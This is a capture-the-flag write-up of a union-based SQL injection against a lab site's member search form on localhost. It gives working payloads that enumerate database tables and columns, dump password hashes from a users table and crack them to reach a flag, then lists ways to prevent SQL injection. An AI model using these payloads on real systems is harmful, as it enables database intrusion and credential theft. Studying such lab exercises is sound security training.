There is a Form to search Member by Id at http://localhost:8080/index.php?page=member

Different test and responses:

- test: "toto"
- response: Unknown column 'toto' in 'where clause'
- request: http://localhost:8080/index.php?page=member&id=toto&Submit=Submit#

- test: "1=1"
- response:
  ID: 1=1
  First name: one
  Surname : me
- request: http://localhost:8080/index.php?page=member&id=1%3D1&Submit=Submit#

- test: "5"
- response:
  ID: 5
  First name: Flag
  Surname : GetThe
- request: http://localhost:8080/index.php?page=member&id=5&Submit=Submit#

- test: ".info()"
- response: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near '()' at line 1
- request: http://localhost:8080/index.php?page=member&id=.info%28%29&Submit=Submit#

The application directly includes user input (.info()) in an SQL query without proper sanitization or parameterization.
As a result, the database engine tries to execute your input as part of the SQL command, which causes a syntax error.

Extracting Information - Union-Based SQLi:
Find the number of columns in the query:

- 1 order by 2,
- 1 order by 3 -> Unknown column '3' in 'order clause'
  GOOD We only have 2 Columns !

Extract Table Names :
Find out what tables exist in the database.
Most databases have a special table called information_schema.tables that lists all tables.

- 1 UNION SELECT 1,table_name FROM information_schema.tables-- -

- 1 UNION SELECT 1,column_name FROM information_schema.columns WHERE table_name=0x7573657273-- -
  Hex Encoding (if quotes are filtered) -> 0x7573657273 is the hex for "users"
  ... Dont really have results ...

Try to find DB names:

- 1 union all select 1,database()
  -> ID: 1 union all select 1,database() First name: one Surname : me
  ID: 1 union all select 1,database() First name: 1 Surname : Member_Sql_Injection

- 1 UNION SELECT 1,table_name FROM information_schema.tables WHERE table_schema=0x4D656D6265725F53716C5F496E6A656374696F6E-- -
  -> ID: 1 UNION SELECT 1,table_name FROM information_schema.tables WHERE table_schema=0x4D656D6265725F53716C5F496E6A656374696F6E-- -
  First name: one
  Surname : me
  ID: 1 UNION SELECT 1,table_name FROM information_schema.tables WHERE table_schema=0x4D656D6265725F53716C5F496E6A656374696F6E-- -
  First name: 1
  Surname : users

We are going to list columns in the table users:
1 UNION SELECT 1,column_name FROM information_schema.columns WHERE table_schema=0x4D656D6265725F53716C5F496E6A656374696F6E AND table_name=0x7573657273-- -
-> user_id
first_name
last_name
town
country
planet
Commentaire
countersign

Extraire les User et Hash pour les decoder:

- 1 UNION SELECT user_id,countersign FROM users-- -

First name: 1
Surname : 2b3366bcfd44f540e630d4dc2b9b06d9
First name: 2
Surname : 60e9032c586fb422e2c16dee6286cf10 -> oktoberfest
First name: 3
Surname : e083b24a01c483437bcf4a9eea7c1b4d
First name: 5
Surname : 5ff9d0165b4f92b14994e5c685cdce28 -> FortyTwo

We use de https://md5.gromweb.com/ to reverse Hash

Now try to get the list of users :

- 1 UNION SELECT user_id,Commentaire FROM users-- -
  First name: 2
  Surname : Aamu on iltaa viisaampi.
  First name: 5
  Surname : Decrypt this password -> then lower all the char. Sh256 on it and it's good !

Then : 'fortytwo'

- echo -n "fortytwo" | sha256sum
  "10a16d834f9b1e4068b25c4c46fe0284e99e44dceaf08098fc83925ba6310ff5 -"

Il semblerait que le Flag soit simplement:

- 10a16d834f9b1e4068b25c4c46fe0284e99e44dceaf08098fc83925ba6310ff5

-
- --> How to Patch or Prevent SQL Injection Vulnerabilities

1. Use Prepared Statements
   Replace dynamic SQL queries with parameterized queries (e.g., PDO in PHP, PreparedStatement in Java).

2. Input Validation and Sanitization
   Validate all user inputs against expected formats (e.g., numbers, strings).
   Sanitize inputs by escaping special characters (e.g., quotes, semicolons).

3. Least Privilege Principle
   Restrict database user permissions to only what’s necessary (e.g., read-only for queries).

4. Web Application Firewall (WAF)
   Deploy a WAF to detect and block SQL injection attempts.

5. Error Handling
   Avoid displaying detailed database errors to users.
   Log errors server-side for debugging.

6. Regular Updates
   Keep database software, libraries, and frameworks up to date.

7. Use ORM Frameworks
   Leverage ORMs (e.g., SQLAlchemy, Hibernate) to abstract and secure database interactions.

8. Escape User Input
   Use built-in functions (e.g., mysqli_real_escape_string in PHP) to escape inputs.
